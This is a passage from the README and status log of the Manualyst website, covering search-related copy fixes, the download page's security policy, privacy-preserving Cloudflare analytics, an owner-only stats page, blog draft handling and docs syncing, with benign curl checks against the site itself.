| The site's text for 0.1.17 | Written and pinned (`test/static/docling-words.test.mjs`, `updates.test.mjs`); live with the deploy that follows the release. Written from the app at c2503b0, the release commit (its release note, README, docs and code). The post's numbers of the comparison with 0.1.16 are the release note's; `npm run check:deploy` fails while a text waits for a number | **The steps for tables and scans** that a Docling of December 2026 got wrong stand in What's new, in the 0.1.17 entry above its bullets (`src/components/DoclingSteps.astro`), with a line under the page's heading that leads to them: the app's update text sends people to `/whats-new` for "what to do". Each part has an address that must stay: `#tables-and-scans`, `#steps-apple-silicon`, `#steps-macos-13`, `#steps-intel`, `#steps-own-docling`, `#steps-afterwards`. **The Docling page** says which Docling Setup installs, how scans are read, what happens when Docling fails, and the measured cost (890 MB, 2 GB, 9 minutes on a busy Mac; the use case on PDF tables has the first two). **Docling needs an Apple silicon Mac** is said on the pages that promise an Intel Mac beside it. Check sources and the command line page have the marks (quotes only), the near misses, Save as CSV, `chats table`, `chats check --marks`, `setup fix docling` and `rebuild --reextract`; the two comparisons say the marks in their own row. No page says that Check sources verifies or guarantees an answer. |
| Compare in the top bar, to an index (2026-12-16) | Written and pinned (`test/static/compare.test.mjs`, `test/browser/header.test.mjs`); not in production. Live checks after the next production deploy: `/compare` answers 200 and `/compare/` ends there, and it is in the live sitemap and `llms.txt`; the bar at 1024 px in Safari and Chrome, signed out and signed in; the phone menu on a real phone shows Compare, and with the phone held sideways it scrolls to Sign in and the download button | Reverses the demotion of 2026-12-12 on the owner's word (2026-12-15). `/compare` lists the four comparison pages and the two comparison posts, each by a title and words the page or `src/lib/guides.ts` already has, with no price, no number about another tool and no outside link; the bar reads How it works, Showcase, Compare, Blog, Docs, and the footer links the index too, since the phone menu needs JavaScript. With a fifth page the open phone menu is taller than a phone held sideways, so below 1024 px it ends with the window and scrolls by itself; where it fits, it looks as before. The home page still has no band. With Compare the bar has about 30 px spare at 1024 px (measured in Chrome, signed out and signed in), less than the 44 px GitHub icon a build with `PUBLIC_GITHUB_REPO` would add. |
| The comparison, reframed and demoted (2026-12-12) | Superseded in part by the row above: the top nav has a Compare entry again, to the index; the rest stands. Written and pinned (`test/static/compare.test.mjs`, `review-copy.test.mjs`); Google's pages read again on 2026-12-12 | The owner's choice after the comparison's review: keep `/compare/notebooklm` and its title with both names, lead with Manualyst, and send to it only people already comparing. The top nav has no Compare entry (the footer keeps "Manualyst vs Gemini Notebook"); the home page has no comparison band, and its answer "How is it different from NotebookLM?" and How it works' "Is it the right tool for you?" open with Manualyst and link the page. On the page: "Choose Manualyst when you want" comes first, then "Choose Gemini Notebook when you want" (four bullets, each with its source); the table opens with Citations, Checking numbers and quotes and a new Recordings and video row (Google: only public YouTube videos with captions); the off-topic Google cells (chat styles, audio languages) are gone, and so are prices, per-plan counts beyond the free 50 and the Regulated work row (one bullet and one sentence instead, with Google's name "Standalone Gemini Notebook Enterprise"); the iOS 17 minimum cites Apple's App Store listing; Manualyst's side is at 0.1.13 (Quick Card, Interactive Guide and Animated Explainer, the Map of the documents, the Patent and Legal kinds, recordings and a video's comments); "no study features" became "study aids such as a quiz are pages you ask for, not built-in tools"; the FAQ has no "Many people will". The blog post `manualyst-vs-gemini-notebook` keeps its date, says Updated 12 December 2026 and has one trade-offs paragraph instead of three "update:" asides. Its facts ledger is `content/sources/manualyst-vs-gemini-notebook.md`. |
| The site's text for AI search (2026-12-12, branch aiseo-fixes) | Written and pinned (`test/static/requirements.test.mjs`, `docs-dates.test.mjs`, `aiseo.test.mjs`); a Vercel preview for the owner, not in production | The audit's on-site fixes. **One requirements sentence** (`REQUIREMENTS` in `src/config.ts`: free, Claude Code with a Claude Pro, Max or Ultra plan or an Anthropic API key, Claude's free plan has no Claude Code) on the home page (hero note and two answers), the download page, the comparison's Cost row and answer, the docs index, llms.txt, the JSON-LD's `softwareRequirements` and the blog's closing card; no page says "no free tier" any more, and llms.txt has "Price: free". Four new docs pages: **Your Claude plan** (`/docs/claude-plan`: plans, the API key and a local model as the app's code handles them, measured usage, what leaves the Mac, what a run may do), **Interactive pages** (`/docs/interactive-pages`: the three buttons, measured time and cost, the look after 0.1.13 marked as not released), **Research papers** and **Patents**, each in the docs' navigation, the docs index, the footer, llms.txt and llms-full.txt. The home page's title and first sentence name the category; the showcase is titled "Paper and patent explainers made with Manualyst", and each explainer has a CreativeWork in its JSON-LD and a visible "Made on" from its build record. The download page says the version, date, price and requirements in its HTML and carries the SoftwareApplication. Docs pages carry a date from git and a TechArticle; the sitemap has `lastmod` for them and the comparison, which also has a WebPage with `dateModified` and "Mac" and "your own Claude plan" in its description and first answer. `/llms-full.txt` is new; llms.txt is linked from the footer and lists the six explainers. The IndexNow key file is in `public/`, with `scripts/indexnow.mjs` (run by hand after a production deploy; never by the build). This README no longer names the Vercel team and project or the DNS records. |
| The install doc | Synced at app 19d21caa (2026-12-26), before the 0.1.19 release was built; read against the app's Setup | `src/pages/docs/install-mac.md` is a copy of the app's `docs/install-macos.md`, which says what the app does from 0.1.16 (updates from Manualyst's service with no account, what a copy at 0.1.11 to 0.1.15 does, Open Download Page, that a copy at 0.1.10 or earlier finds no newer version) and, from 0.1.19, that Setup asks who answers. `scripts/sync-docs.mjs` writes a link to a page of this site without its host, and adds the site's three parts: the sentence at step 1 ("No account is needed."), an opening sentence with the minimum macOS (13, which the app's doc does not state) and a Questions section before Sources; it refuses an app doc from before #192. |
| The content review for AI search (2026-12-12, branch aiseo-content) | Written and pinned (`test/static/aiseo-content.test.mjs`, with pins updated in `updates.test.mjs` and `review-copy.test.mjs`); a Vercel preview for the owner, not in production | Every page read against the app at 528bfb3 (0.1.13). **Questions sections:** ten docs pages and the Check sources post end with a visible "Questions" section of real questions, and `src/lib/faq.ts` reads them back from the page's own HTML into its FAQPage, so the structured data holds exactly what the page shows (Google shows FAQ rich results only for some sites; the sections are for readers and the other engines). **A new docs page**, Owner's manuals (`/docs/manuals`: how to ask about a car, appliance, electronics or tool manual and get the printed page; the item kinds, the profile, recalls, drawings, other languages; ledger `content/sources/manuals.md`), in the docs' navigation, the index, the footer, llms.txt and llms-full.txt, and linked from the home page. **Corrected claims:** the figure rule as the app has it (every figure under 20 in a document, else those on pages with little text) on the home page, How it works, the comparison, llms.txt; the page check's network; Check sources' outcomes and a number no source gave ("46 of its 54", now the recorded 28 of 54); the recordings post's one-hour limit and speaker labels; the artifacts post's sandbox; OCR measured on scanned patents; "Claude subscription" where a plan or an API key works; the graph build's `--model`; "before this release" on evergreen docs; What's new's requirements line; the Purcell explainer's aside and every explainer's advisor note. **Release posts** keep their words, with a dated "Since then" note under each limit a later release lifted. **One Person** (`#founder`) is the Organization's founder and every owner's post's author on every page. Posts changed here say Updated 12 December 2026; the others keep their dates. |
| The name as the app's name (2026-12-12, branch aiseo-content) | Written and pinned (`test/static/brand.test.mjs`); a Vercel preview for the owner, not in production; whether Google shows "Manualyst" as the site's name and the home page for a search of the name is a live check after the next production deploy and a recrawl | A search for "manualyst" got an AI Overview calling it a misspelling of "manualist" and showed the site's name as its domain. Following Google's site-names guide: the home page's title starts with the name ("Manualyst: a free Mac app to ask your manuals and documents", through Base's `homeTitle`; every other page's title still ends with "\| Manualyst"); the WebSite node has `alternateName` ("Manualyst app", "Manualyst for Mac") and the home page's canonical address as `url`. **One definition** (`DEFINITION` in `src/config.ts`, the lede's first sentence, unchanged) is said word for word by the lede, the home page's new first question "What is Manualyst?" (in its FAQPage too, with one sentence on the spelling, said nowhere else), the Organization's new `description` (as its maker), the SoftwareApplication's `description` (which also gets `alternateName` "Manualyst for Mac"), and the openings of llms.txt and llms-full.txt. No `sameAs`: which accounts to link is the owner's decision. |
| The independent review of the content review (2026-12-12, branch aiseo-content) | Written and pinned (`test/static/aiseo-content.test.mjs`, "the independent review's fixes", with pins updated there); a Vercel preview for the owner, not in production | **What goes to Claude:** the project's profile (a set of documents' context) goes to Claude with every question (the app's `contextBlock`, unmasked), so no page says only "your question and the pages" any more: Owner's manuals (which said the profile stays on the Mac, and now says a serial number or vehicle identification number typed into it goes too), Legal (both places), Your Claude plan, Patents, Research papers, the home page, How it works, Privacy and the comparison. **When figures are described:** Owner's manuals, the comparison and llms.txt say that a document over 40 pages (or 120,000 characters, or 40 figures) waits for the owner's go, with an estimate. **Owner's manuals** says the figure rule once, and its questions are ones the page does not already answer (a scanned manual first). No Questions section opens with "Can AI" any more. **Check sources:** the docs ask how to use it ("number only", checking a page the assistant made), the post whether it uses AI. Interactive pages loses a note about its build records; the comparison post links Owner's manuals; `src/lib/faq.ts` names the test file that exists, and a test holds every such name in `src/lib/` and `scripts/` to an existing file. Nits: the 0.1.8 post's note after its bullet, a dated note on 0.1.4's opening, "28 of 54" as the count before the looser readings, one "Updated" on the recordings post, the Skill note's exceptions in the artifacts post, a repeated "only in a drawing" on the home page. |
| The owner's decisions on the site (2026-12-13, branch aiseo-content) | Written and pinned (`test/static/owner-decisions.test.mjs`, the redirect through `test/lib/vercel-serve.mjs`, which now models `redirects`); not in production. Live checks after the next production deploy: `curl -sI https://manualyst.com/blog/manualyst-vs-gemini-notebook` and the same with a trailing slash end on a 308 to `/compare/notebooklm`, and `/download/windows` answers 200 with its `noindex` | **The comparison post folded into the comparison.** `manualyst-vs-gemini-notebook` (2026-11-30) is gone: its post, its Open Graph image and its calendar row (a "Folded posts" note keeps the record, and its ledger says what moved). What the page lacked moved into `src/lib/compare.ts`: the post's "Using both" examples in the answer "Can I use both?" (so in the FAQPage too), "with no phone app" in Where it runs, and links to Owner's manuals (the link e062be4 had added to the post), Interactive pages and Check sources from their rows; the page stays Manualyst-led and linked from the footer only. Its address answers a permanent redirect (308) to `/compare/notebooklm` from `vercel.json`, with or without a trailing slash; the blog index, the Comparison tag (it was its only post), RSS, the sitemap, llms.txt and llms-full.txt no longer name it. **The graphify post, fixed and published.** `graphify-code-and-document-graphs`, a draft since 2026-12-02 whose last section said document graphs were "not built yet", is rewritten for what 0.1.5 shipped (document graphs whose every relation quotes its page, the shim and relay around every Claude call, four read-only graph tools, the Map of the documents) with the code-graph measurements kept, checked against the app at 528bfb3 (ledger: `content/sources/graphify-code-and-document-graphs.md`), and published on 2026-12-13 (never published before) with a new title and Open Graph image. It links Document graphs, and Document graphs links it. **`/download/windows` hidden from search** until Windows launches: `noindex`, out of the sitemap, no link from the footer or the home page's closing band (the Mac download page keeps its "Looking for Windows?"), not in robots.txt's Disallow. |
| The Semrush findings (2026-12-13, branch aiseo-content) | Written and pinned (`test/static/semrush-content.test.mjs`, with pins updated in `aiseo-content.test.mjs`, `aiseo.test.mjs`, `compare.test.mjs`, `owner-decisions.test.mjs` and `updates.test.mjs`); not in production. Live checks after the next production deploy: the new post answers 200 and is in the sitemap; Google Search Console's URL inspection of `/compare/notebooklm`, `/blog/notebooklm-alternatives-mac` and a thin tag page (noindex) | Questions people search for (Semrush, US, 2026-12-12 and 13), each on the page that owns it and true to the app: "NotebookLM alternative for Mac" in the comparison's title and heading (`TITLE`, `HEADING` in `src/lib/compare.ts`) with "Is there an alternative to NotebookLM that runs on a Mac?", "Is Manualyst a free NotebookLM alternative?" and "Is NotebookLM free?" (from Google's plans page as read on 2026-12-12); "Which AI is best at reading PDFs?" on the home page, answered with the printed page and Check sources' dated measurement, no claim to be best; "Is Claude Code free?", a Pro subscription and "Can Claude Code read PDFs?" on Your Claude plan (the local-model question left, since its section answers it; the page keeps five); Owner's manuals headed "Ask your owner's manual a question and get the page"; the YouTube timestamp on Recordings, the quick reference card on Interactive pages, "Explain a research paper with AI, cited to the page", the claims of a patent, and reviewing court documents privately, each saying what goes to Claude. The showcase's titles lead with a `topic` (papers.ts). **A new post**, `notebooklm-alternatives-mac` (comparison, published 2026-12-13): Manualyst, Elephas, Open Notebook, AnythingLLM and Claude Projects beside Gemini Notebook, every other tool's line from its own page read that day (ledger `content/sources/notebooklm-alternatives-mac.md`), linked with the comparison both ways. **The site audit:** posts whose title would pass about 60 characters with the suffix get a `metaTitle` for the `<title>` only (the heading and BlogPosting keep `title`), and no indexable page's title passes 70; a tag page with one or two published posts (`THIN_TAG`, `src/lib/tags.ts`) is noindex and out of the sitemap, still linked from its posts; the install page's four links whose text was their address now carry their titles, through a fourth addition in `scripts/sync-docs.mjs` (re-synced at app 528bfb3), which stops on a bare address it cannot name. The `/showcase/<slug>/full` pages the audit lists as blocked are noindex on purpose (the showcase page is the one to find) and stay so. |
| The final review of the Semrush findings (2026-12-13, branch aiseo-content) | Written and pinned (`test/static/semrush-content.test.mjs`, "the final review's fixes", with pins updated in `aiseo.test.mjs` and `docs-dates.test.mjs`); not in production. Live checks after the next production deploy: the sitemap's lastmod for `/compare/notebooklm` reads 2026-12-13 | The NotebookLM alternatives post gives Elephas's two Personal prices ("$19 a month, or $15 a month billed yearly", from elephas.app/pricing as the ledger has it) and its Mac requirement, macOS 14 or later on Apple silicon (elephas.app, read 2026-12-13 and added to the ledger); its FAQ says the project's profile goes to Claude with every question; its heading says Manualyst has no setting for a local model, as /docs/claude-plan does. /docs/check-sources explains "number only" with a torque table's "Torque (lb-ft)" header, a case the app's check reports so, and says a plain cell under a % header counts as found (app `lib/sourcecheck.mjs`, `bareCell`). /docs/recordings says the project's context goes to Claude with the transcript, in its list and its FAQ. The home page keeps the question "Which AI is best at reading PDFs?" as people search it, and its answer opens by saying no tool has been shown best and Manualyst was not measured against others. Nits: the comparison's dateModified and lastmod are `MODIFIED_ISO` (2026-12-13), apart from `CHECKED_ISO`, the day Google's pages were read; a plainer research papers heading, "Explainers of a paper, each cited to its pages"; a stray space in `src/lib/drafts.ts` reverted; a long line in recordings.md wrapped. |

**After the old GitHub releases were deleted** (a commit of its own, after 0.1.11 was out, **pushed only
once the flip was live**: it changes `scripts/check-release.mjs`, so its push starts
`.github/workflows/release-check.yml`, which checks the gate alone and fails while the live page is not the
sign-in one): the posts that
linked a release page (`release-0-1-4` to `release-0-1-10` and `recordings-cited-transcripts`) read on
without the link; their ledgers in `content/sources/` carry a note that the release records they cite can
no longer be opened; the blog skill tells a release post to link `/download/mac`; and the GitHub branch of
`mac.astro` with its script, `PUBLIC_RELEASE_REPO`, the fourth hash and `https://api.github.com` in the
policy, `src/lib/pick-dmg.js`, the release fixture and the GitHub half of the release check are gone
(`test/static/release.test.mjs` and `updates.test.mjs` pin that nothing of them is left and that no built
page names the releases repository). The older release posts still say, as history, that the app offered
each release itself; What's new's lede and every newer page say what a copy at 0.1.10 or earlier does now.
Lighthouse does not run on the download page: its script reads the newest release from the service, the tests
never reach the network, and Lighthouse has no stand-in for the service, so the failed read would be a console
error, which costs best practices its 100. Its live run is a check under "Page visits and the
owner's stats".

**The site cannot go to production without the variable.** Every other page sends its reader to `/download/mac`,
so `scripts/check-content.mjs` fails a production build on Vercel itself (`VERCEL=1`,
`VERCEL_ENV=production`) whose `/download/mac` is not the open page, naming the variable to set; local builds,
CI and previews are not stopped (`test/static/updates.test.mjs`). A preview without the variable shows "This
build offers no download". The variable and the deploy go together: a build of this code with the old
`signin` stops, and so does a build of the older code with `open`.

**Undoing the open page has two halves.** Promoting the deployment before it brings the sign-in page back at once.
Then, so that the next build and the weekly check agree with it: set `PUBLIC_DOWNLOADS` back to `signin` in Vercel,
for a deploy of the older code, and revert the commits of `scripts/check-release.mjs`, which fails on a page that
asks for a sign-in. The service needs no undo: its signed-in routes never changed.

**Push no branch that has the new release check before the open page is live.** `.github/workflows/release-check.yml`
runs on a push of any branch, not only main, when the push touches `scripts/check-release.mjs` or the workflow, and it
asks the live site: before the deploy that run fails, and so does one of a revert while the open page is still live.

**Two things to keep in mind.** The policy's hashes are of the bytes this build emits: deploy a preview first
and open `/download/mac` there before production, since a build that emitted other bytes would stop the
layout's inline scripts there (the theme, the phone menu, the reveal on scroll). And any inline script added
to `Base.astro` later must be allowed in the `/download/mac` entry too; the static test fails until it is.
(Analytics, #203, added none: its loader is a file, and the hashes did not change.)

**Live checks** (none can run before the deploys they name):

- on `/download/mac` the theme toggle and the phone menu work, and the browser's console shows no
  Content-Security-Policy error; `curl -sI https://manualyst.com/download/mac` shows the policy once,
  `Referrer-Policy: strict-origin` once and no `X-Robots-Tag`;
- at the deploy of the open page: a preview built with `PUBLIC_DOWNLOADS=open` shows the two links on
  `/download/mac`, and its console shows no Content-Security-Policy error (the hashes are of the bytes that
  build emits); a production build without the variable stops at the content check with "not the open
  download page";
- at the same deploy, on a Mac: the version is the service's newest, the checksums list both files, and
  `shasum -a 256` of each downloaded file prints the value shown; on an Intel Mac its link is the first one; the
  file opens and passes Gatekeeper;
- on a real iPhone and iPad: the sentence, the button opens the share sheet with `https://manualyst.com/download/mac`
  (AirDrop to the Mac opens the page there), and the two links are in the closed part;
- in Safari and Firefox on a real device: the click downloads and the page stays in place;
- `npm run check:release` after the deploy of the open page: every line `ok`, and the Monday run of the Release check is green;
- the header on a phone: the menu shows "Sign in" under the pages; after signing in on `/signin` and going to
  another page in the same tab it shows "Account"; nothing in the bar moves as a page loads, at 320 and 390 px
  and on a desktop;
- the footer's Support link opens a message to the support mailbox, and so do the links on Privacy and `/signin`;
- the `mailto:` links are not rewritten on the live site: `curl -s https://manualyst.com/privacy` holds
  `mailto:support@manualyst.com` as written, with no `/cdn-cgi/l/email-protection` address and no
  `email-decode` script (Cloudflare's Email Obfuscation would add both, and the `/signin` policy refuses that script);
- after the deploy of the commit that follows the deletion of the old releases: `curl -sI
  https://manualyst.com/download/mac` shows the shorter policy (three hashes, no `https://api.github.com`),
  the page's console still shows no Content-Security-Policy error, no post links a release page, and
  `PUBLIC_RELEASE_REPO` can be removed from the Vercel project;
- at a window 1024 px wide: the bar holds the pages, the theme button, the account link and the download button
  on one row, and nothing scrolls sideways. With the GitHub icon (once `PUBLIC_GITHUB_REPO` is set) it does not
  hold them beside Compare: see the Status row "Compare in the top bar, to an index".

## Page visits and the owner's stats

The site's half of app issue #203 (the Worker's half is `workers/api`, its README): page visits counted by
Cloudflare Web Analytics, an owner-only page for the service's own numbers, and what Privacy says about both.

| Part | Status | What it is |
| --- | --- | --- |
| Page visits | Built and tested against stand-ins; **counts nothing until the token is set** (below) | `public/analytics.js`, loaded as a module by `src/layouts/Base.astro` on every page of the site's layout. On `https://manualyst.com` and `www` it adds Cloudflare's beacon as the tag Cloudflare documents for a site it does not proxy, `<script defer src="https://static.cloudflareinsights.com/beacon.min.js" data-cf-beacon='{"token":"<token>","spa":false}'>`: a classic script, not a module (the beacon reads its settings through `document.currentScript`, which a module does not have); the beacon reports to `https://cloudflareinsights.com/cdn-cgi/rum`. No cookie, nothing in the browser's storage, no consent banner. On any other host (a Vercel preview, `npm run dev`, the tests, Lighthouse) the loader adds nothing, so nothing but the live site ever reaches Cloudflare. |
| Never counted | Same | The viewer (`/s`, `/s/<id>`), `/report`, `/signin` and `/admin` use the bare layout and never load the file; the 404 page turns it off (`analytics={false}`), since it is served for any address at all, a mistyped shared link among them. The loader refuses those paths by itself too, and any address whose fragment or query holds `k=`. The policies of the viewer and of the forms do not name Cloudflare's analytics hosts, so a beacon added there by anything would be refused. A shared page's address and key never reach an analytics service, and a visit that came from a shared page carries no referrer (the viewer sends none). |
| The token | A placeholder | `ANALYTICS_TOKEN` in `public/analytics.js`, the one place it is written, is 32 zeros until the site exists in Cloudflare Web Analytics. It is public by design. `scripts/check-content.mjs` fails a production build on Vercel itself (`VERCEL=1`, `VERCEL_ENV=production`) while it is a placeholder, not a token's shape, or the file is missing; local builds, CI and previews pass. So **the next production deploy is blocked until the token is set**, on purpose. The loader refuses a placeholder by itself as well, so a build that got past the guard would load nothing. No test names the token's value. |
| The download page's policy | Built and tested | The two hosts above are in the `/download/mac` entry of `vercel.json`, and the build fails when a page with the loader lacks one (see "The download page"). The loader added no inline script, so the hashes are unchanged. It works in both builds of the page (with and without `PUBLIC_DOWNLOADS=open`). |
| `/admin` | Built, tested in Chrome against a stand-in | `src/pages/admin.astro` and `public/share/admin.js`. The sign-in parts of `/signin`, then `GET /v1/admin/stats`: accounts by status, sign-ups, sign-ins and downloads per day for the last 30 days, the clients, downloads per version, the downloads without an account apart from the signed-in ones each time (a service that does not name them yet is read as none); and a lookup of one address (`GET /v1/admin/activity?email=`): each sign-in and download with its time and client. The Worker alone decides who the owner is (`ADMIN_EMAILS` and an approved account); the page knows no address. Anyone else gets the service's 403, shown as "This page is for the site's owner." with no data. Signing out takes every number off the page, and an answer that arrives after it is dropped. A page the browser kept and shows again on Back is emptied and starts over, so it shows nothing after a sign-out elsewhere. As built, and without JavaScript, the page holds nothing. `noindex`, in no sitemap, linked from nowhere (not from the header, for anyone); `vercel.json` gives it the policy and headers of `/signin`. |
| The accounts list on `/admin` (app issue #208) | Built, tested in Chrome against a stand-in; needs the Worker of the same change first (its README, "Setting up the accounts list") | `public/share/admin-accounts.js`, under "Accounts": `GET /v1/admin/accounts`, waiting accounts first, then the newest, each with its address, status, sign-up, last sign-in, downloads and live links, and one button: Approve, Pause or Resume. The service names the change an account can have and has the rules; the page only offers it. A change is asked once more in the page, with the address and what happens, then goes out by the account's id (`POST /v1/admin/accounts/<id>/<change>`), and the row says what came of it: done and emailed, done but not emailed, not done and what the account is now, or no answer, which is never called a no. When the email may not have gone, the row says so and names the admin script's notice command. When the service says the emailed code is older than ten minutes, the page asks for a new one (with Turnstile, as signing in does), puts the new session in place of the old one, ends the old one, and shows the change again: the code alone makes nothing. Addresses are text, in no attribute. Signing out takes the list, an open question and the code step away. |
| Privacy | Written | What a sign-in keeps (the account, the time, which client; no IP address, nothing of the browser), why, for 12 months and sooner on a delete; that page visits are counted by Cloudflare Web Analytics without cookies; that the viewer, Report and sign-in are never counted. `test/static/privacy.test.mjs` pins the sentences and reads each fact from the Worker's own files (migration `0004`'s columns, `KEEP_DAYS`, the three clients, where a row is written and deleted). "No analytics" is gone from the page, and Turnstile's sentence now names the owner's page too. |

**Why a loader and not Cloudflare's tag in the layout.** A tag in the markup would be requested from
Cloudflare by every test, preview and Lighthouse run (the tests never reach the network), would have to be
left out of some pages by the layout alone, and could not look at the address before loading. The loader is
one more small file of the site's own (deferred, as every module is), decides in one place, and is the same
bytes the Node tests import. The cost: the beacon's own weight is not in the local Lighthouse run, which
measures the page with the loader and nothing behind it, and a Vercel preview cannot show the beacon
working, so its first real run is production (live checks below).

**What the coordinator sets at deploy.**

1. In the Cloudflare dashboard, Web Analytics, add the site `manualyst.com` (the manual setup: the site is
   not proxied through Cloudflare) and copy the token from the snippet it shows.
2. Put it in `ANALYTICS_TOKEN` in `public/analytics.js`, run `npm test` and commit. Until then a production
   build on Vercel stops.
3. The Worker first (its README, "Setting up the stats": migration `0004`, then `ADMIN_EMAILS` in the deploy
   config, then the deploy), then the site.

**Not done here.** The header shows no link to `/admin`, also for the owner: the header's script asks the
service nothing, by design, so it cannot know who the owner is. `/signin`, `/report` and the 404 page are
not counted, beyond what #203 asked (the viewer and `/admin`): the first two are pages of the sharing service
under a policy that allows no other host's script, and Report's address holds a shared link's id.

**Live checks** (none can run before the deploys they name):

- right after the production deploy with the real token: on `https://manualyst.com/` and
  `/download/mac` the browser's console shows no Content-Security-Policy error, the Network tab shows
  `beacon.min.js` loaded once (its tag carries `data-cf-beacon` with the token) and a POST to `cloudflareinsights.com/cdn-cgi/rum` answered
  2xx (the browser tests answer for both hosts; this is Cloudflare itself, and the first time the beacon runs
  anywhere);
- a few minutes later the visit shows in Cloudflare Web Analytics for `manualyst.com`, with the page's path;
- `/s/<id>#k=...` of a real share, `/report`, `/signin`, `/admin` and a made-up address: no request to
  either Cloudflare analytics host, and after a day none of those paths is in the dashboard's list of pages;
- Lighthouse (PageSpeed Insights, or Chrome's own) on the live home page and `/download/mac`, desktop and
  mobile: the budgets of this README's table still hold with the real beacon (performance 99 and 95, best
  practices 100); the local run cannot measure it;
- `curl -sI https://manualyst.com/admin`: the policy of `/signin`, `X-Robots-Tag: noindex, nofollow,
  noarchive` and `Referrer-Policy: strict-origin`, each once;
- signed in at `https://manualyst.com/admin` as the owner: the stats show, with today's own sign-in counted
  on today's line under "from the site", and a download without an account in its own column; a lookup of the owner's address lists that sign-in with the right
  time in UTC; with another account (or signed out) the page shows its one sentence and no number;
- there too, the accounts list (the Worker's README, live checks 39 to 46): the real Turnstile check appears in
  the new-code step, beside the sign-in's own widget, and passes;
- with ad blocking on, the page works as before and logs nothing but the blocked request.

## Blog and the draft switch

**Writing a post (app issue #93).** The procedure is the `manualyst-blog` skill in
`.claude/skills/manualyst-blog/` (voice, sources and facts, post kinds, the template, and
`scripts/rehearse.mjs`, a publish rehearsal of one draft). The skill is the owner's local file: it names
deployment details, so it is git-ignored and not in this public repository, and a checkout without it skips its
tests. The schedule and record of every post is
`content/calendar.md`, which the coordinator's loop reads; each post's facts ledger is
`content/sources/<slug>.md`. Neither folder is built into the site.

Posts are Markdown files in `src/content/blog/` (schema in `src/content.config.ts`: title, description,
pubDate, updated, tags, draft, author, ogImage). Reading time is computed from the text.

Every list of posts (the blog index, the tag pages, "More from the blog", RSS, `llms.txt`) shows the newest
first, from one sort (`src/lib/post-order.js`, through `src/lib/drafts.ts`): the later `pubDate` first; among
posts of one day, a release post (`release-X-Y-Z`) with the higher version first, compared as numbers, and
every other pair by slug. So two releases published on one day list the later one first, with no change to a
post's front matter.

**Drafts.** A post with `draft: true` is built only where `src/lib/drafts.ts` shows drafts:

| Build | Drafts |
| --- | --- |
| Vercel preview (`VERCEL_ENV=preview`) | shown, with a Draft banner and chip, `noindex` |
| Vercel production (`VERCEL_ENV=production`) | never built, listed, linked, fed or mapped |
| Local `npm run build` | hidden; `SITE_DRAFTS=1 npm run build` shows them |

RSS, the sitemap and `llms.txt` list approved posts only, in every build. With no approved post, production
has no Blog link in the header or footer and `/blog` is `noindex` with "No posts yet". The content check fails a
production build that holds a draft marker, a draft's page or a link to one (second lock).

**Published:** five posts, 2026-11-30: the four drafts the owner approved ("Check sources", "Building on Docling",
"Manualyst vs Gemini Notebook: when to use which", "Interactive artifacts with Claude Code: what we learned") and
"MLX Whisper in Docling, and what Manualyst adds on top", written and published in the same round under the
owner's go-ahead for production (listed for review under item 5 below). With no draft left, production has the Blog link in the header
and footer, and `/blog` is indexable.

**To publish a post:** the owner approves it, sets `draft: false` in its front matter, commits, and deploys to
production. Mind the links between posts: three posts link to `/blog/check-sources`, so approve that one first (or
together with them); a production build that links a draft fails the content check, by design. Run `node scripts/make-og.mjs` after a title change (it renders `public/og/<slug>.png`; Vercel's
build has no browser, so the PNGs are committed).

## Docs pages

- Every docs page shows when it was published, or "Updated" with the day its content last changed, and carries
  a TechArticle and a BreadcrumbList in its JSON-LD; the sitemap gives the same day as `lastmod`. The dates are
  `src/lib/doc-dates.ts`, written from `git log` (a deploy from the Vercel CLI has no history to read), and
  `test/static/docs-dates.test.mjs` holds them to `git log`: **change a page's `modified` there in the same commit
  as a real change to its text**, never for a typo or a redeploy.
- `claude-plan.md`, `research-papers.md`, `patents.md` and `interactive-pages.md` (12 December 2026, the AI search
  audit) are written from the app's code and README at main b5000f3 and from claude.com/pricing and Claude Code's
  docs, read that day; their facts and sources are in `content/sources/<page>.md`. The API key and local model
  sections say what the app's code does with them (`lib/claude.mjs` runEnv passes the environment through; every
  run loads Claude Code's own settings) and that neither was run live.

- `src/pages/docs/install-mac.md` is a copy of the app's `docs/install-macos.md`. When that file
  changes, run `MANUALYST_REPO=/path/to/app npm run sync:docs` (default `../bronco`) and commit.
  With `MANUALYST_REV=<short sha>` the page's source line names the app commit; the copy for 0.1.11 was
  synced at app 8556256. The script refuses a file with an em dash, and one that still says updates ask
  GitHub. It adds the site's one sentence, at the end of step 1 ("No account is needed."), and stops when
  step 1 no longer ends where that sentence goes. Never edit the copy by hand: fix the app's doc, then sync.
- `share-link.md` (0.1.11) is written from the app's `desktop/release-notes/v0.1.11.md` and its README
  Status rows for #191 and #192 (read at app d5c231a, unchanged at the build's 590ba0f), and from this README's "Private links" for what the viewer
  does. It says that Share link was tested against stand-ins only. `recordings.md` gained "Names for the
  speakers" and "A YouTube video's comments" from the same notes and the rows for #188, #193 and #184.
- `document-graphs.md`, `legal.md`, `other-apps.md` and the last four command sections of `cli.md` (app issue
  #207) are written from the app's code at v0.1.11: the names in `public/index.html` and
  `public/graph-map.js`, the limits and rates in `lib/enrich.mjs` and `lib/graphschema.mjs`,
  `prompts/kinds/legal.md`, `lib/outsidemcp.mjs` and `scripts/`. `test/static/review-copy.test.mjs` pins the
  sentences that name one; check them there when the app changes.
- `recordings.md`, `check-sources.md` and `docling.md` (prepared for 0.1.4) are written from the app's README
  (Recordings, Check sources under an answer, the setup utility), its Status rows for #74, #49, #73 and #76, and
  the wording of `setup/checks.mjs` and `lib/doclingchoice.mjs`.
- `quick-start.md`, `phone.md` and `cli.md` are the user parts of the app's README, rewritten for the
  site, with the first project's examples replaced by a kitchen appliance. Check them against the
  README when it changes. **Not written:** a Tailscale page. The README has no Tailscale section, so
  there is nothing true to say yet.

## Content rules (and the check that enforces some of them)

`npm run build` ends with `scripts/check-content.mjs`, which fails on any of these in `dist/`:
"Ford", "Bronco", "order guide", "VIN" outside a sentence saying it is never sent, a `/Users/` path, a
scratch path, the owner's username or handle, an email address, a trycloudflare link, the owner's tunnel host,
a claude.ai publish link, a personal shopping link, a key in a link, an API key, the attack command from the
research-paper explainer, an em dash (character or entity), an en dash in front of a word (a `--flag` that
smart punctuation rewrote; smart punctuation is off in `astro.config.mjs`), and, in a production build, any
draft post.

The rest is by review: every claim must be true of the current app (the README's Status table: Working may be
stated as shipped, Built is marked "preview", source-only features say "from the source"), the positioning is
"any item or document set", never one product, and every image, video and quote is approved by the owner
before production (list below).

## The Semrush checklist (14 December 2026)

The work list of the Semrush trial (`semrush-cli/analysis/manualyst-opportunities.md`, P1 to P3), done with every
